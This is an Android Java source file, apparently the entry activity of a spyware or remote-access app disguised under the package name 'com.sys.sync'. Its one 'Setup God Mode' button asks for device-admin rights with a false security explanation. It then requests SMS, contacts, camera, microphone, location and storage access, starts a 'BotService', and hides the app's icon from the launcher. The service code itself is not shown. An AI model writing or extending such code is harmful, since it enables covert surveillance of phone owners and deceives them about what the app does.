package com.sys.sync;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Button;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Button btn = new Button(this);
        btn.setText("Setup God Mode");
        setContentView(btn);

        btn.setOnClickListener(v -> {
            // 1. Device Admin Activate
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, DeviceAdmin.class);
            if (!dpm.isAdminActive(admin)) {
                Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System requires these permissions for security.");
                startActivity(intent);
            }

            // 2. Request Permissions
            List<String> perms = new ArrayList<>();
            perms.add(Manifest.permission.READ_SMS);
            perms.add(Manifest.permission.READ_CONTACTS);
            perms.add(Manifest.permission.CAMERA);
            perms.add(Manifest.permission.RECORD_AUDIO);
            perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
            perms.add(Manifest.permission.POST_NOTIFICATIONS);
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            
            if (Build.VERSION.SDK_INT >= 33) {
                perms.add(Manifest.permission.READ_MEDIA_IMAGES);
            }

            requestPermissions(perms.toArray(new String[0]), 100);
        });
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        // Start Service
        Intent svc = new Intent(this, BotService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        Toast.makeText(this, "System Sync Started. App will now hide.", Toast.LENGTH_LONG).show();

        // Hide Icon AFTER starting service (Delay of 2 seconds)
        new android.os.Handler().postDelayed(() -> {
            getPackageManager().setComponentEnabledSetting(getComponentName(),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
            finishAffinity(); // Close the app
        }, 2000);
    }
}
